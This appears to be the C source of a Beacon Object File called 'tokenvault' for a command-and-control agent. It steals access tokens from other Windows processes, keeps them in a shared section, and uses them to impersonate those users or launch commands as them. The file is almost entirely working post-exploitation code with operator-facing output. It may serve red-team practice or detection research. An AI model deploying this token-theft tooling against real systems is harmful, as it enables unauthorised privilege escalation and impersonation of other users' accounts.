/*
 * bof-tokenvault <store|list|use|exec|drop|clear|revert|whoami> [name] [args]
 *
 * A small token store that survives across BOF invocations inside the same
 * agent process.
 *
 *   store <name> [pid]   duplicate the token of PID (default: this process)
 *                        into a primary token and remember its handle
 *   list                 show stored entries and validate the handles
 *   use <name>           ImpersonateLoggedOnUser with the stored token
 *   exec <name> <cmd>    spawn a process with the stored token
 *                        (needs SeImpersonatePrivilege)
 *   drop <name>          close and forget one entry
 *   clear                close and forget every entry
 *   revert               RevertToSelf on the current thread
 *   whoami               show the thread/process token in use
 *
 * Storage is a pagefile-backed named section (Local\AdaptixTokenVault).
 * Token handles are process-local, so entries are only meaningful while the
 * agent process lives; after an agent restart list shows them as stale.
 * The section handle is intentionally kept open so the name table survives
 * between BOF calls; the token handles themselves also stay open until drop.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"
#include "tokenhelpers.h"

#define VAULT_MAGIC 0x54564C54UL   /* 'TVLT' */
#define VAULT_MAX   32
#define VAULT_NAME  "Local\\AdaptixTokenVault"

typedef struct {
    char name[48];
    ULONG_PTR handle;
    DWORD pid;
} BOF_VAULT_ENTRY;

typedef struct {
    ULONG magic;
    ULONG count;
    BOF_VAULT_ENTRY entries[VAULT_MAX];
} BOF_VAULT;

static void enable_priv(const char *name)
{
    HANDLE tok = NULL;
    TOKEN_PRIVILEGES tp;
    LUID luid;

    if (!ADVAPI32$OpenProcessToken(KERNEL32$GetCurrentProcess(),
                                   TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &tok))
        return;
    if (ADVAPI32$LookupPrivilegeValueA(NULL, name, &luid)) {
        tp.PrivilegeCount = 1;
        tp.Privileges[0].Luid = luid;
        tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        ADVAPI32$AdjustTokenPrivileges(tok, FALSE, &tp, sizeof(tp), NULL, NULL);
    }
    KERNEL32$CloseHandle(tok);
}

static BOF_VAULT *vault_open(void)
{
    HANDLE m;
    BOF_VAULT *v;
    DWORD last;

    m = KERNEL32$CreateFileMappingA(INVALID_HANDLE_VALUE, NULL, PAGE_READWRITE,
                                    0, sizeof(BOF_VAULT), VAULT_NAME);
    if (!m)
        return NULL;
    last = KERNEL32$GetLastError();

    v = (BOF_VAULT *)KERNEL32$MapViewOfFile(m, FILE_MAP_ALL_ACCESS, 0, 0,
                                            sizeof(BOF_VAULT));
    if (!v) {
        KERNEL32$CloseHandle(m);
        return NULL;
    }

    if (last != ERROR_ALREADY_EXISTS || v->magic != VAULT_MAGIC) {
        bof_memzero(v, sizeof(*v));
        v->magic = VAULT_MAGIC;
    }
    if (v->count > VAULT_MAX) v->count = 0;

    /* m is deliberately not closed: it keeps the named section alive so a
     * later BOF invocation can find the same entry table. */
    return v;
}

static int find_entry(BOF_VAULT *v, const char *name)
{
    ULONG i;
    for (i = 0; i < v->count; i++)
        if (bof_stricmp(v->entries[i].name, name) == 0)
            return (int)i;
    return -1;
}

static int entry_valid(BOF_VAULT_ENTRY *e)
{
    HANDLE h = (HANDLE)e->handle;
    DWORD need = 0;
    BYTE buf[256];
    return ADVAPI32$GetTokenInformation(h, TokenUser, buf, sizeof(buf), &need)
           ? 1 : 0;
}

static void close_entry(BOF_VAULT_ENTRY *e)
{
    if (e->handle) {
        KERNEL32$CloseHandle((HANDLE)e->handle);
        e->handle = 0;
    }
}

static void cmd_store(BOF_VAULT *v, const char *name, const char *pidp)
{
    DWORD pid = 0;
    HANDLE hp = NULL, tok = NULL, dup = NULL;
    int slot;

    if (!name || !name[0]) {
        BeaconPrintf(CALLBACK_ERROR, "usage: tokenvault store <name> [pid]\n");
        return;
    }
    if (pidp && pidp[0]) pid = (DWORD)bof_atoi(pidp);
    if (!pid) pid = KERNEL32$GetCurrentProcessId();

    if (pid == KERNEL32$GetCurrentProcessId()) {
        hp = KERNEL32$GetCurrentProcess();
    } else {
        hp = KERNEL32$OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
        if (!hp) {
            bof_error_win32("OpenProcess", KERNEL32$GetLastError(),
                            "cannot open the source process");
            bof_error_num("pid", pid);
            return;
        }
    }

    if (!ADVAPI32$OpenProcessToken(hp, TOKEN_DUPLICATE | TOKEN_QUERY |
                                   TOKEN_ASSIGN_PRIMARY, &tok)) {
        bof_error_win32("OpenProcessToken", KERNEL32$GetLastError(),
                        "cannot open the source token (SeDebugPrivilege may help)");
        bof_error_num("pid", pid);
        if (hp != KERNEL32$GetCurrentProcess()) KERNEL32$CloseHandle(hp);
        return;
    }
    if (!ADVAPI32$DuplicateTokenEx(tok, TOKEN_ALL_ACCESS, NULL,
                                   SecurityImpersonation, TokenPrimary, &dup)) {
        bof_error_win32("DuplicateTokenEx", KERNEL32$GetLastError(),
                        "cannot create a primary token");
        KERNEL32$CloseHandle(tok);
        if (hp != KERNEL32$GetCurrentProcess()) KERNEL32$CloseHandle(hp);
        return;
    }
    KERNEL32$CloseHandle(tok);
    if (hp != KERNEL32$GetCurrentProcess()) KERNEL32$CloseHandle(hp);

    slot = find_entry(v, name);
    if (slot < 0) {
        if (v->count >= VAULT_MAX) {
            BeaconPrintf(CALLBACK_ERROR,
                         "vault is full (%d entries); drop one first\n", VAULT_MAX);
            KERNEL32$CloseHandle(dup);
            return;
        }
        slot = (int)v->count++;
        bof_strncpy(v->entries[slot].name, name, sizeof(v->entries[slot].name));
    } else {
        close_entry(&v->entries[slot]);
    }
    v->entries[slot].handle = (ULONG_PTR)dup;
    v->entries[slot].pid = pid;

    {
        char line[512];
        bof_token_line(dup, line, sizeof(line));
        BeaconPrintf(CALLBACK_OUTPUT, "[+] stored \"%s\" (pid %lu): %s\n",
                     v->entries[slot].name, (unsigned long)pid, line);
    }
}

static void cmd_list(BOF_VAULT *v)
{
    ULONG i;

    BeaconPrintf(CALLBACK_OUTPUT,
                 "================ token vault (%lu/%d) ================\n",
                 (unsigned long)v->count, VAULT_MAX);
    if (!v->count) {
        BeaconPrintf(CALLBACK_OUTPUT, "  (empty)\n");
        return;
    }
    for (i = 0; i < v->count; i++) {
        BOF_VAULT_ENTRY *e = &v->entries[i];
        if (entry_valid(e)) {
            char line[512];
            bof_token_line((HANDLE)e->handle, line, sizeof(line));
            BeaconPrintf(CALLBACK_OUTPUT, "  %-20s pid %-6lu %s\n",
                         e->name, (unsigned long)e->pid, line);
        } else {
            BeaconPrintf(CALLBACK_OUTPUT,
                         "  %-20s pid %-6lu <stale handle; re-store>\n",
                         e->name, (unsigned long)e->pid);
        }
    }
}

static BOF_VAULT_ENTRY *need_entry(BOF_VAULT *v, const char *name)
{
    int slot = name && name[0] ? find_entry(v, name) : -1;
    if (slot < 0) {
        BeaconPrintf(CALLBACK_ERROR, "no vault entry named \"%s\"\n",
                     name ? name : "");
        return NULL;
    }
    if (!entry_valid(&v->entries[slot])) {
        BeaconPrintf(CALLBACK_ERROR,
                     "entry \"%s\" holds a stale token handle; re-store it\n",
                     name);
        return NULL;
    }
    return &v->entries[slot];
}

static void cmd_use(BOF_VAULT *v, const char *name)
{
    BOF_VAULT_ENTRY *e = need_entry(v, name);
    if (!e) return;

    if (ADVAPI32$ImpersonateLoggedOnUser((HANDLE)e->handle)) {
        char line[512];
        bof_token_line((HANDLE)e->handle, line, sizeof(line));
        BeaconPrintf(CALLBACK_OUTPUT, "[+] impersonating %s\n", line);
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] applies to the current agent thread; run tokenvault revert\n");
    } else {
        bof_error_win32("ImpersonateLoggedOnUser", KERNEL32$GetLastError(),
                        "the token lacks TOKEN_IMPERSONATE or is not usable");
    }
}

static void cmd_exec(BOF_VAULT *v, const char *name, const char *cmd)
{
    BOF_VAULT_ENTRY *e = need_entry(v, name);
    STARTUPINFOW si;
    PROCESS_INFORMATION pi;
    wchar_t wcmd[2048];
    char line[512];

    if (!e) return;
    if (!cmd || !cmd[0]) {
        BeaconPrintf(CALLBACK_ERROR, "usage: tokenvault exec <name> <command>\n");
        return;
    }

    enable_priv("SeImpersonatePrivilege");
    bof_a2w(cmd, wcmd, 2048);
    bof_memzero(&si, sizeof(si));
    bof_memzero(&pi, sizeof(pi));
    si.cb = sizeof(si);
    si.lpDesktop = L"winsta0\\default";

    if (ADVAPI32$CreateProcessWithTokenW((HANDLE)e->handle, 0, NULL, wcmd,
            CREATE_NEW_CONSOLE, NULL, NULL, &si, &pi)) {
        bof_token_line((HANDLE)e->handle, line, sizeof(line));
        BeaconPrintf(CALLBACK_OUTPUT, "[+] started PID %lu as %s\n",
                     (unsigned long)pi.dwProcessId, line);
        BeaconPrintf(CALLBACK_OUTPUT, "[*] command: %s\n", cmd);
        KERNEL32$CloseHandle(pi.hThread);
        KERNEL32$CloseHandle(pi.hProcess);
    } else {
        bof_error_win32("CreateProcessWithTokenW", KERNEL32$GetLastError(),
                        "requires SeImpersonatePrivilege and a usable primary token");
    }
}

static void cmd_drop(BOF_VAULT *v, const char *name)
{
    int slot = name && name[0] ? find_entry(v, name) : -1;

    if (slot < 0) {
        BeaconPrintf(CALLBACK_ERROR, "no vault entry named \"%s\"\n",
                     name ? name : "");
        return;
    }
    close_entry(&v->entries[slot]);
    if ((ULONG)(slot + 1) < v->count) {
        bof_memmove(&v->entries[slot], &v->entries[slot + 1],
                    (v->count - (ULONG)slot - 1) * sizeof(BOF_VAULT_ENTRY));
    }
    v->count--;
    bof_memzero(&v->entries[v->count], sizeof(BOF_VAULT_ENTRY));
    BeaconPrintf(CALLBACK_OUTPUT, "[+] dropped \"%s\"\n", name);
}

static void cmd_clear(BOF_VAULT *v)
{
    ULONG i, n = v->count;

    for (i = 0; i < n; i++)
        close_entry(&v->entries[i]);
    bof_memzero(v->entries, sizeof(v->entries));
    v->count = 0;
    BeaconPrintf(CALLBACK_OUTPUT, "[+] closed %lu vault entr%s\n",
                 (unsigned long)n, n == 1 ? "y" : "ies");
}

static void cmd_whoami(void)
{
    HANDLE tok = NULL;
    char line[512];

    if (ADVAPI32$OpenThreadToken(KERNEL32$GetCurrentThread(), TOKEN_QUERY,
                                 TRUE, &tok)) {
        bof_token_line(tok, line, sizeof(line));
        BeaconPrintf(CALLBACK_OUTPUT, "[*] thread token   : %s\n", line);
        KERNEL32$CloseHandle(tok);
    } else {
        BeaconPrintf(CALLBACK_OUTPUT, "[*] thread token   : none (not impersonating)\n");
    }

    if (ADVAPI32$OpenProcessToken(KERNEL32$GetCurrentProcess(), TOKEN_QUERY,
                                  &tok)) {
        bof_token_line(tok, line, sizeof(line));
        BeaconPrintf(CALLBACK_OUTPUT, "[*] process token : %s\n", line);
        KERNEL32$CloseHandle(tok);
    }
}

void go(char *args, int alen)
{
    datap parser;
    char *op = "", *name = "", *extra = "";
    int olen = 0, nlen = 0, elen = 0;
    BOF_VAULT *v;

    BeaconDataParse(&parser, args, alen);
    op = BeaconDataExtract(&parser, &olen);
    name = BeaconDataExtract(&parser, &nlen);
    extra = BeaconDataExtract(&parser, &elen);
    if (!op) op = "";
    if (!name) name = "";
    if (!extra) extra = "";

    if (bof_stricmp(op, "revert") == 0) {
        if (ADVAPI32$RevertToSelf())
            BeaconPrintf(CALLBACK_OUTPUT, "[+] reverted to the agent token\n");
        else
            bof_error_win32("RevertToSelf", KERNEL32$GetLastError(),
                            "no impersonation token was active");
        return;
    }
    if (bof_stricmp(op, "whoami") == 0) {
        cmd_whoami();
        return;
    }

    v = vault_open();
    if (!v) {
        bof_error_win32("CreateFileMapping(token vault)", KERNEL32$GetLastError(),
                        "cannot create or open the shared token table");
        return;
    }

    if (bof_stricmp(op, "store") == 0) {
        cmd_store(v, name, extra);
    } else if (bof_stricmp(op, "list") == 0) {
        cmd_list(v);
    } else if (bof_stricmp(op, "use") == 0) {
        cmd_use(v, name);
    } else if (bof_stricmp(op, "exec") == 0) {
        cmd_exec(v, name, extra);
    } else if (bof_stricmp(op, "drop") == 0) {
        cmd_drop(v, name);
    } else if (bof_stricmp(op, "clear") == 0) {
        cmd_clear(v);
    } else {
        BeaconPrintf(CALLBACK_ERROR,
                     "usage: tokenvault <store|list|use|exec|drop|clear|revert|whoami> [name] [args]\n");
    }

    KERNEL32$UnmapViewOfFile(v);
}
